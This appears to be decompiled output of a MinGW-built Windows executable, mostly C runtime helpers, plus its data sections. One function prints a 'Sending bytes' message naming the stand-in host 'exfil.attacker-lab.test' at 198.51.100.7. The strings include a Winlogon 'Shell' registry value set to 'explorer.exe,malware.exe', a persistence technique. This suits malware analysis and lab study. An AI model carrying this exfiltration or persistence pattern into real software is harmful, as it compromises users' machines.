      return (ulonglong)(uVar3 << (bVar4 & 0x1f) | 0x3ff00000) << 0x20;
    }
  }
  return (ulonglong)(uVar3 | 0x3ff00000) << 0x20 | uVar6;
}




longlong FUN_140007200(undefined8 param_1,int *param_2,int *param_3)

{
  uint *puVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  longlong lVar7;
  byte bVar8;
  uint uVar9;
  uint uVar10;
  
  lVar7 = FUN_1400067b0(1);
  if (lVar7 != 0) {
    uVar9 = (uint)((ulonglong)param_1 >> 0x20);
    uVar10 = uVar9 & 0xfffff;
    uVar9 = uVar9 >> 0x14 & 0x7ff;
    if (uVar9 != 0) {
      uVar10 = uVar10 | 0x100000;
    }
    uVar5 = (uint)param_1;
    if (uVar5 == 0) {
      iVar6 = 1;
      iVar3 = 0;
      for (uVar5 = uVar10; (uVar5 & 1) == 0; uVar5 = uVar5 >> 1 | 0x80000000) {
        iVar3 = iVar3 + 1;
      }
      *(undefined4 *)(lVar7 + 0x14) = 1;
      iVar2 = iVar3 + 0x20;
      *(uint *)(lVar7 + 0x18) = uVar10 >> ((byte)iVar3 & 0x1f);
    }
    else {
      iVar2 = 0;
      for (uVar4 = uVar5; (uVar4 & 1) == 0; uVar4 = uVar4 >> 1 | 0x80000000) {
        iVar2 = iVar2 + 1;
      }
      bVar8 = (byte)iVar2;
      uVar5 = uVar5 >> (bVar8 & 0x1f);
      if (iVar2 != 0) {
        uVar5 = uVar5 | uVar10 << (0x20 - bVar8 & 0x1f);
        uVar10 = uVar10 >> (bVar8 & 0x1f);
      }
      *(uint *)(lVar7 + 0x18) = uVar5;
      iVar6 = 2 - (uint)(uVar10 == 0);
      *(uint *)(lVar7 + 0x1c) = uVar10;
      *(int *)(lVar7 + 0x14) = iVar6;
    }
    if (uVar9 != 0) {
      *param_2 = (uVar9 - 0x433) + iVar2;
      *param_3 = 0x35 - iVar2;
      return lVar7;
    }
    puVar1 = (uint *)(lVar7 + 0x14 + (longlong)iVar6 * 4);
    uVar10 = 0x1f;
    if (*puVar1 != 0) {
      for (; *puVar1 >> uVar10 == 0; uVar10 = uVar10 - 1) {
      }
    }
    *param_2 = iVar2 + -0x432;
    *param_3 = iVar6 * 0x20 - (uVar10 ^ 0x1f);
  }
  return lVar7;
}




void FUN_140007320(char *param_1,char *param_2)

{
  char cVar1;
  
  cVar1 = *param_2;
  *param_1 = cVar1;
  while (cVar1 != '\0') {
    param_2 = param_2 + 1;
    cVar1 = *param_2;
    param_1 = param_1 + 1;
    *param_1 = cVar1;
  }
  return;
}




ulonglong FUN_140007350(char *param_1,ulonglong param_2)

{
  char *pcVar1;
  ulonglong uVar2;
  
  uVar2 = 0;
  pcVar1 = param_1;
  if (param_2 != 0) {
    do {
      if (*pcVar1 == '\0') {
        return uVar2;
      }
      pcVar1 = pcVar1 + 1;
      uVar2 = (longlong)pcVar1 - (longlong)param_1;
    } while (uVar2 < param_2);
  }
  return uVar2;
}




longlong FUN_140007380(longlong param_1,longlong param_2)

{
  longlong lVar1;
  
  lVar1 = 0;
  if (param_2 != 0) {
    do {
      if (*(short *)(param_1 + lVar1 * 2) == 0) {
        return param_2;
      }
      lVar1 = lVar1 + 1;
    } while (param_2 != lVar1);
  }
  return param_2;
}




undefined * FUN_1400073b0(void)

{
  return *(undefined **)PTR___imp__fmode_140009810;
}




undefined * FUN_1400073c0(void)

{
  return *(undefined **)PTR___imp__commode_140009800;
}




void FUN_1400073d0(FILE *param_1)

{
  FILE *pFVar1;
  
  pFVar1 = FUN_1400074d0(0);
  if (pFVar1 <= param_1) {
    pFVar1 = FUN_1400074d0(0x13);
    if (param_1 <= pFVar1) {
      pFVar1 = FUN_1400074d0(0);
      _lock((int)((longlong)param_1 - (longlong)pFVar1 >> 4) * -0x55555555 + 0x10);
      param_1->_flag = param_1->_flag | 0x8000;
      return;
    }
  }
                    /* WARNING: Could not recover jumptable at 0x000140007403. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  EnterCriticalSection((LPCRITICAL_SECTION)(param_1 + 1));
  return;
}




void FUN_140007440(FILE *param_1)

{
  FILE *pFVar1;
  
  pFVar1 = FUN_1400074d0(0);
  if (pFVar1 <= param_1) {
    pFVar1 = FUN_1400074d0(0x13);
    if (param_1 <= pFVar1) {
      param_1->_flag = param_1->_flag & 0xffff7fff;
      pFVar1 = FUN_1400074d0(0);
      _unlock((int)((longlong)param_1 - (longlong)pFVar1 >> 4) * -0x55555555 + 0x10);
      return;
    }
  }
                    /* WARNING: Could not recover jumptable at 0x000140007473. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  LeaveCriticalSection((LPCRITICAL_SECTION)(param_1 + 1));
  return;
}




undefined8 FUN_1400074b0(void)

{
  return DAT_14000cb60;
}




undefined8 FUN_1400074c0(undefined8 param_1)

{
  undefined8 uVar1;
  
  uVar1 = DAT_14000cb60;
  LOCK();
  DAT_14000cb60 = param_1;
  UNLOCK();
  return uVar1;
}




FILE * FUN_1400074d0(uint param_1)

{
  FILE *pFVar1;
  
  pFVar1 = __iob_func();
  return pFVar1 + param_1;
}




int FUN_140007500(LPSTR param_1,WCHAR param_2,UINT param_3,int param_4)

{
  int iVar1;
  int *piVar2;
  WCHAR local_res10 [12];
  BOOL local_c;
  
  local_res10[0] = param_2;
  if (param_3 == 0) {
    if (0xff < (ushort)param_2) {
LAB_140007570:
      piVar2 = _errno();
      *piVar2 = 0x2a;
      return -1;
    }
    *param_1 = (CHAR)param_2;
    iVar1 = 1;
  }
  else {
    local_c = 0;
    iVar1 = WideCharToMultiByte(param_3,0,local_res10,1,param_1,param_4,(LPCSTR)0x0,&local_c);
    if ((iVar1 == 0) || (local_c != 0)) goto LAB_140007570;
  }
  return iVar1;
}




longlong FUN_140007590(LPSTR param_1,WCHAR param_2)

{
  int iVar1;
  UINT UVar2;
  CHAR local_2d [13];
  
  if (param_1 == (LPSTR)0x0) {
    param_1 = local_2d;
  }
  iVar1 = ___mb_cur_max_func();
  UVar2 = ___lc_codepage_func();
  iVar1 = FUN_140007500(param_1,param_2,UVar2,iVar1);
  return (longlong)iVar1;
}




ulonglong FUN_1400075e0(LPSTR param_1,undefined8 *param_2,ulonglong param_3)

{
  UINT UVar1;
  int iVar2;
  int iVar3;
  WCHAR *pWVar4;
  ulonglong uVar5;
  CHAR local_4d [13];
  
  uVar5 = 0;
  UVar1 = ___lc_codepage_func();
  iVar2 = ___mb_cur_max_func();
  pWVar4 = (WCHAR *)*param_2;
  if (pWVar4 != (WCHAR *)0x0) {
    if (param_1 == (LPSTR)0x0) {
      while (iVar3 = FUN_140007500(local_4d,*pWVar4,UVar1,iVar2), 0 < iVar3) {
        uVar5 = uVar5 + (longlong)iVar3;
        if (local_4d[iVar3 + -1] == '\0') {
          return uVar5 - 1;
        }
        pWVar4 = pWVar4 + 1;
      }
LAB_140007663:
      uVar5 = 0xffffffffffffffff;
    }
    else {
      if (param_3 != 0) {
        do {
          iVar3 = FUN_140007500(param_1,*pWVar4,UVar1,iVar2);
          if (iVar3 < 1) goto LAB_140007663;
          param_1 = param_1 + iVar3;
          uVar5 = uVar5 + (longlong)iVar3;
          if (param_1[-1] == '\0') {
            *param_2 = 0;
            return uVar5 - 1;
          }
          pWVar4 = pWVar4 + 1;
        } while (uVar5 < param_3);
      }
      *param_2 = pWVar4;
    }
  }
  return uVar5;
}




undefined8
FUN_1400076f0(LPWSTR param_1,byte *param_2,longlong param_3,byte *param_4,UINT param_5,uint param_6)

{
  byte TestChar;
  uint uVar1;
  char cVar2;
  BOOL BVar3;
  int iVar4;
  int *piVar5;
  undefined4 local_1c;
  
  if (param_2 == (byte *)0x0) {
    return 0;
  }
  if (param_3 == 0) {
    return 0xfffffffe;
  }
  local_1c = *(undefined4 *)param_4;
  TestChar = *param_2;
  param_4[0] = 0;
  param_4[1] = 0;
  param_4[2] = 0;
  param_4[3] = 0;
  if (TestChar == 0) {
    *param_1 = L'\0';
    return 0;
  }
  if (param_6 < 2) {
LAB_1400077a0:
    if (param_5 == 0) {
      *param_1 = (ushort)*param_2;
      return 1;
    }
    iVar4 = MultiByteToWideChar(param_5,8,(LPCSTR)param_2,1,param_1,1);
    if (iVar4 != 0) {
      return 1;
    }
  }
  else {
    cVar2 = (char)local_1c;
    if (cVar2 == '\0') {
      BVar3 = IsDBCSLeadByteEx(param_5,TestChar);
      if (BVar3 == 0) goto LAB_1400077a0;
      if (param_3 == 1) {
        *param_4 = *param_2;
        return 0xfffffffe;
      }
    }
    else {
      uVar1 = (uint)local_1c >> 0x10;
      local_1c._2_2_ = (undefined2)uVar1;
      local_1c._0_2_ = CONCAT11(TestChar,cVar2);
      param_2 = (byte *)&local_1c;
    }
    iVar4 = MultiByteToWideChar(param_5,8,(LPCSTR)param_2,2,param_1,1);
    if (iVar4 != 0) {
      return 2;
    }
  }
  piVar5 = _errno();
  *piVar5 = 0x2a;
  return 0xffffffff;
}




longlong FUN_140007840(LPWSTR param_1,byte *param_2,longlong param_3,byte *param_4)

{
  uint uVar1;
  UINT UVar2;
  undefined8 uVar3;
  byte *pbVar4;
  WCHAR local_3a [5];
  
  local_3a[0] = L'\0';
  if (param_1 == (LPWSTR)0x0) {
    param_1 = local_3a;
  }
  uVar1 = ___mb_cur_max_func();
  UVar2 = ___lc_codepage_func();
  pbVar4 = &DAT_14000cb78;
  if (param_4 != (byte *)0x0) {
    pbVar4 = param_4;
  }
  uVar3 = FUN_1400076f0(param_1,param_2,param_3,pbVar4,UVar2,uVar1);
  return (longlong)(int)uVar3;
}




ulonglong FUN_1400078b0(LPWSTR param_1,longlong *param_2,ulonglong param_3,byte *param_4)

{
  UINT UVar1;
  uint uVar2;
  int iVar3;
  undefined8 uVar4;
  byte *pbVar5;
  ulonglong uVar6;
  WCHAR local_4a [5];
  
  if (param_4 == (byte *)0x0) {
    param_4 = &DAT_14000cb74;
  }
  UVar1 = ___lc_codepage_func();
  uVar2 = ___mb_cur_max_func();
  if ((param_2 == (longlong *)0x0) || (pbVar5 = (byte *)*param_2, pbVar5 == (byte *)0x0)) {
    uVar6 = 0;
  }
  else if (param_1 == (LPWSTR)0x0) {
    uVar6 = 0;
    local_4a[0] = L'\0';
    while( true ) {
      uVar4 = FUN_1400076f0(local_4a,pbVar5 + uVar6,(ulonglong)uVar2,param_4,UVar1,uVar2);
      if ((int)uVar4 < 1) break;
      pbVar5 = (byte *)*param_2;
      uVar6 = uVar6 + (longlong)(int)uVar4;
    }
  }
  else {
    uVar6 = 0;
    if (param_3 != 0) {
      do {
        uVar4 = FUN_1400076f0(param_1,pbVar5,param_3 - uVar6,param_4,UVar1,uVar2);
        iVar3 = (int)uVar4;
        if (iVar3 < 1) {
          if (param_3 <= uVar6) {
            return uVar6;
          }
          if (iVar3 == 0) {
            *param_2 = 0;
            return uVar6;
          }
          return uVar6;
        }
        param_1 = param_1 + 1;
        uVar6 = uVar6 + (longlong)iVar3;
        pbVar5 = (byte *)(*param_2 + (longlong)iVar3);
        *param_2 = (longlong)pbVar5;
      } while (uVar6 < param_3);
    }
  }
  return uVar6;
}




longlong FUN_1400079d0(byte *param_1,longlong param_2,byte *param_3)

{
  uint uVar1;
  UINT UVar2;
  undefined8 uVar3;
  WCHAR local_2a;
  
  local_2a = L'\0';
  uVar1 = ___mb_cur_max_func();
  UVar2 = ___lc_codepage_func();
  if (param_3 == (byte *)0x0) {
    param_3 = &DAT_14000cb70;
  }
  uVar3 = FUN_1400076f0(&local_2a,param_1,param_2,param_3,UVar2,uVar1);
  return (longlong)(int)uVar3;
}




undefined8 FUN_140007bd0(void)

{
  FUN_140001640();
  FUN_140001500();
  FUN_140001480("[*] Sending %zu bytes to %s (%s:%d)\n",0xe,"exfil.attacker-lab.test","198.51.100.7"
               );
  return 0;
}



/* ==== DATA APPENDIX: initialized data sections (exported by the decompile step) ==== */
/* section .data @ 0x140008000 (4096 bytes) */
static const unsigned char data_140008010[] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x00};
static const unsigned char data_140008030[] = {0xff, 0xff, 0xff, 0xff, 0x00};
static const unsigned char data_140008044[] = {0xc3, 0xbf, 0xff, 0xff, 0xc0, 0x3f, 0x00};
/* bytes 140008000:407c 140008003:4001 140008020:02 140008040:40 14000804c:01 140008054:0e 140008060:a0c1 140008063:4001 140008070:b073 140008073:4001 140008080:c073 140008083:4001 */
/* bytes 140008090:4074 140008093:4001 140008098:d073 14000809b:4001 1400080a0:b074 1400080a3:4001 1400080a8:c074 1400080ab:4001 1400080b0:d074 1400080b3:4001 */
/* section .rdata @ 0x140009000 (4096 bytes) */
static const char data_140009000[] = "[*] Sending %zu bytes to %s (%s:%d)\x0a";
static const char data_140009025[] = "198.51.100.7";
static const char data_140009032[] = "exfil.attacker-lab.test";
static const char data_140009050[] = "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
static const char data_140009086[] = "Shell";
static const char data_14000908c[] = "explorer.exe,malware.exe";
static const char data_140009120[] = "Argument domain error (DOMAIN)";
static const char data_14000913f[] = "Argument singularity (SIGN)";
static const char data_140009160[] = "Overflow range error (OVERFLOW)";
static const char data_140009180[] = "Partial loss of significance (PLOSS)";
static const char data_1400091a8[] = "Total loss of significance (TLOSS)";
static const char data_1400091d0[] = "The result is too small to be represented (UNDERFLOW)";
static const char data_140009206[] = "Unknown error";
static const char data_140009218[] = "_matherr(): %s in %s(%g, %g)  (retval=%g)\x0a";
static const unsigned char data_140009244[] = {0xe8, 0x85, 0xff, 0xff, 0x9c, 0x85, 0xff, 0xff, 0x34, 0x85, 0xff, 0xff, 0xbc, 0x85, 0xff, 0xff, 0xcc, 0x85, 0xff, 0xff, 0xdc, 0x85, 0xff, 0xff, 0xac, 0x85, 0xff, 0xff, 0x4d, 0x69, 0x6e, 0x67, 0x77, 0x2d, 0x77, 0x36, 0x34, 0x20, 0x72, 0x75, 0x6e, 0x74, 0x69, 0x6d, 0x65, 0x20, 0x66, 0x61, 0x69, 0x6c, 0x75, 0x72, 0x65, 0x3a, 0x0a, 0x00};
static const char data_140009280[] = "Address %p has no image-section";
static const char data_1400092a0[] = "  VirtualQuery failed for %d bytes at address %p";
static const char data_1400092d8[] = "  VirtualProtect failed with code 0x%x";
static const char data_140009300[] = "  Unknown pseudo relocation protocol version %d.\x0a";
static const char data_140009338[] = "  Unknown pseudo relocation bit size %d.\x0a";
static const char data_140009368[] = "%d bit pseudo relocation at %p out of range, targeting %p, yielding the value %p.\x0a";
static const unsigned char data_1400093c0[] = {0x78, 0x8a, 0xff, 0xff, 0x78, 0x8a, 0xff, 0xff, 0x78, 0x8a, 0xff, 0xff, 0x78, 0x8a, 0xff, 0xff, 0x78, 0x8a, 0xff, 0xff, 0xf0, 0x8a, 0xff, 0xff, 0x78, 0x8a, 0xff, 0xff, 0x30, 0x8b, 0xff, 0xff, 0xf0, 0x8a, 0xff, 0xff, 0xcb, 0x8a, 0xff, 0xff, 0x00};
static const char data_1400093f0[] = "(null)";
static const wchar_t data_1400093f8[] = L"(null)";
static const unsigned char data_140009410[] = {0x4c, 0xb3, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xda, 0xb5, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x05, 0xb5, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x1b, 0xb5, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x86, 0xb5, 0xff, 0xff, 0xbf, 0xb5, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x64, 0xb3, 0xff, 0xff, 0x7f, 0xb3, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x99, 0xb3, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xb4, 0xb3, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x58, 0xb4, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x87, 0xb4, 0xff, 0xff, 0xb1, 0xb4, 0xff, 0xff, 0xdb, 0xb4, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x8a, 0xb1, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xc0, 0xb1, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x3d, 0xb6, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x10, 0xb0, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xd5, 0xb1, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x5e, 0xb2, 0xff, 0xff, 0x87, 0xb0, 0xff, 0xff, 0x24, 0xb3, 0xff, 0xff, 0xfc, 0xb2, 0xff, 0xff, 0xc1, 0xb2, 0xff, 0xff, 0xfc, 0xb0, 0xff, 0xff, 0x87, 0xb0, 0xff, 0xff, 0x70, 0xb0, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x6a, 0xb1, 0xff, 0xff, 0x1c, 0xb1, 0xff, 0xff, 0x38, 0xb1, 0xff, 0xff, 0x10, 0xb0, 0xff, 0xff, 0xcf, 0xb0, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x99, 0xb2, 0xff, 0xff, 0x70, 0xb0, 0xff, 0xff, 0x10, 0xb0, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x10, 0xb0, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x70, 0xb0, 0xff, 0xff, 0x00};
static const char data_140009580[] = "Infinity";
static const unsigned char data_140009596[] = {0xf8, 0x3f, 0x61, 0x43, 0x6f, 0x63, 0xa7, 0x87, 0xd2, 0x3f, 0xb3, 0xc8, 0x60, 0x8b, 0x28, 0x8a, 0xc6, 0x3f, 0xfb, 0x79, 0x9f, 0x50, 0x13, 0x44, 0xd3, 0x3f, 0x04, 0xfa, 0x7d, 0x9d, 0x16, 0x2d, 0x94, 0x3c, 0x32, 0x5a, 0x47, 0x55, 0x13, 0x44, 0xd3, 0x3f, 0x00};
static const unsigned char data_140009674[] = {0x80, 0x84, 0x2e, 0x41, 0x00};
static const unsigned char data_14000967c[] = {0xd0, 0x12, 0x63, 0x41, 0x00};
static const unsigned char data_140009684[] = {0x84, 0xd7, 0x97, 0x41, 0x00};
static const unsigned char data_14000968c[] = {0x65, 0xcd, 0xcd, 0x41, 0x00};
static const unsigned char data_140009693[] = {0x20, 0x5f, 0xa0, 0x02, 0x42, 0x00};
static const unsigned char data_14000969b[] = {0xe8, 0x76, 0x48, 0x37, 0x42, 0x00};
static const unsigned char data_1400096a3[] = {0xa2, 0x94, 0x1a, 0x6d, 0x42, 0x00};
static const unsigned char data_1400096aa[] = {0x40, 0xe5, 0x9c, 0x30, 0xa2, 0x42, 0x00};
static const unsigned char data_1400096b2[] = {0x90, 0x1e, 0xc4, 0xbc, 0xd6, 0x42, 0x00};
static const unsigned char data_1400096ba[] = {0x34, 0x26, 0xf5, 0x6b, 0x0c, 0x43, 0x00};
static const unsigned char data_1400096c1[] = {0x80, 0xe0, 0x37, 0x79, 0xc3, 0x41, 0x43, 0x00};
static const unsigned char data_1400096c9[] = {0xa0, 0xd8, 0x85, 0x57, 0x34, 0x76, 0x43, 0x00};
static const unsigned char data_1400096d1[] = {0xc8, 0x4e, 0x67, 0x6d, 0xc1, 0xab, 0x43, 0x00};
static const unsigned char data_1400096d9[] = {0x3d, 0x91, 0x60, 0xe4, 0x58, 0xe1, 0x43, 0x40, 0x8c, 0xb5, 0x78, 0x1d, 0xaf, 0x15, 0x44, 0x50, 0xef, 0xe2, 0xd6, 0xe4, 0x1a, 0x4b, 0x44, 0x92, 0xd5, 0x4d, 0x06, 0xcf, 0xf0, 0x80, 0x44, 0x00};
static const unsigned char data_140009700[] = {0xbc, 0x89, 0xd8, 0x97, 0xb2, 0xd2, 0x9c, 0x3c, 0x33, 0xa7, 0xa8, 0xd5, 0x23, 0xf6, 0x49, 0x39, 0x3d, 0xa7, 0xf4, 0x44, 0xfd, 0x0f, 0xa5, 0x32, 0x9d, 0x97, 0x8c, 0xcf, 0x08, 0xba, 0x5b, 0x25, 0x43, 0x6f, 0xac, 0x64, 0x28, 0x06, 0xc8, 0x0a, 0x00};
static const unsigned char data_140009741[] = {0x80, 0xe0, 0x37, 0x79, 0xc3, 0x41, 0x43, 0x17, 0x6e, 0x05, 0xb5, 0xb5, 0xb8, 0x93, 0x46, 0xf5, 0xf9, 0x3f, 0xe9, 0x03, 0x4f, 0x38, 0x4d, 0x32, 0x1d, 0x30, 0xf9, 0x48, 0x77, 0x82, 0x5a, 0x3c, 0xbf, 0x73, 0x7f, 0xdd, 0x4f, 0x15, 0x75, 0x01, 0x00};
static const char data_140009940[] = "GCC: (GNU) 13-win32";
static const char data_140009960[] = "GCC: (GNU) 13-win32";
static const char data_140009980[] = "GCC: (GNU) 13-win32";
static const char data_1400099a0[] = "GCC: (GNU) 13-win32";
static const char data_1400099c0[] = "GCC: (GNU) 13-win32";
static const char data_1400099e0[] = "GCC: (GNU) 13-win32";
static const char data_140009a00[] = "GCC: (GNU) 13-win32";
static const char data_140009a20[] = "GCC: (GNU) 13-win32";
static const char data_140009a40[] = "GCC: (GNU) 13-win32";
static const char data_140009a60[] = "GCC: (GNU) 13-win32";
static const char data_140009a80[] = "GCC: (GNU) 13-win32";
static const char data_140009aa0[] = "GCC: (GNU) 13-win32";
static const char data_140009ac0[] = "GCC: (GNU) 13-win32";
static const char data_140009ae0[] = "GCC: (GNU) 13-win32";
static const char data_140009b00[] = "GCC: (GNU) 13-win32";
static const char data_140009b20[] = "GCC: (GNU) 13-win32";
static const char data_140009b40[] = "GCC: (GNU) 13-win32";
static const char data_140009b60[] = "GCC: (GNU) 13-win32";
static const char data_140009b80[] = "GCC: (GNU) 13-win32";
static const char data_140009ba0[] = "GCC: (GNU) 13-win32";
static const char data_140009bc0[] = "GCC: (GNU) 13-win32";
static const char data_140009be0[] = "GCC: (GNU) 13-win32";
static const char data_140009c00[] = "GCC: (GNU) 13-win32";
static const char data_140009c20[] = "GCC: (GNU) 13-win32";
static const char data_140009c40[] = "GCC: (GNU) 13-win32";
static const char data_140009c60[] = "GCC: (GNU) 13-win32";
static const char data_140009c80[] = "GCC: (GNU) 13-win32";
static const char data_140009ca0[] = "GCC: (GNU) 13-win32";
static const char data_140009cc0[] = "GCC: (GNU) 13-win32";
static const char data_140009ce0[] = "GCC: (GNU) 13-win32";
static const char data_140009d00[] = "GCC: (GNU) 13-win32";
static const char data_140009d20[] = "GCC: (GNU) 13-win32";
static const char data_140009d40[] = "GCC: (GNU) 13-win32";
static const char data_140009d60[] = "GCC: (GNU) 13-win32";
static const char data_140009d80[] = "GCC: (GNU) 13-win32";
static const char data_140009da0[] = "GCC: (GNU) 13-win32";
static const char data_140009dc0[] = "GCC: (GNU) 13-win32";
static const char data_140009de0[] = "GCC: (GNU) 13-win32";
static const char data_140009e00[] = "GCC: (GNU) 13-win32";
static const char data_140009e20[] = "GCC: (GNU) 13-win32";
/* bytes 1400090c0:a016 1400090c3:4001 1400090e1:f0 1400090e3:4001 1400090e8:08f0 1400090eb:4001 1400090f0:7cc0 1400090f3:4001 1400090f8:38e0 1400090fb:4001 140009406:4e614e 14000940a:496e66 */
/* bytes 140009589:4e614e 14000958d:30 1400095c6:f03f 1400095ce:2440 1400095d6:0840 1400095de:1c40 1400095e6:1440 1400095f7:80 140009606:e03f 140009620:05 140009624:19 140009628:7d */
/* bytes 140009646:f03f 14000964e:2440 140009656:5940 14000965d:408f40 140009665:88c340 14000966d:6af840 14000976c:02 140009774:01 140009780:2080 140009783:4001 140009790:3080 140009793:4001 */
/* bytes 1400097a0:207c 1400097a3:4001 1400097b0:409e 1400097b3:4001 1400097c0:409e 1400097c3:4001 1400097d0:c090 1400097d3:4001 1400097e3:4001 1400097f0:a8d2 1400097f3:4001 140009800:d8d2 */
/* bytes 140009803:4001 140009810:e8d2 140009813:4001 140009820:90c0 140009823:4001 140009830:78c0 140009833:4001 140009840:74c0 140009843:4001 140009850:70c0 140009853:4001 140009860:d0c0 */
/* bytes 140009863:4001 140009870:40c0 140009873:4001 140009880:48c0 140009883:4001 140009890:4096 140009893:4001 1400098a1:e0 1400098a3:4001 1400098b0:10e0 1400098b3:4001 1400098c0:18e0 */
/* bytes 1400098c3:4001 1400098d0:28e0 1400098d3:4001 1400098e0:80c0 1400098e3:4001 1400098f0:50c0 1400098f3:4001 140009900:c0c0 140009903:4001 140009910:e01d 140009913:4001 140009920:4017 */
/* bytes 140009923:4001 140009930:60c0 140009933:4001 */
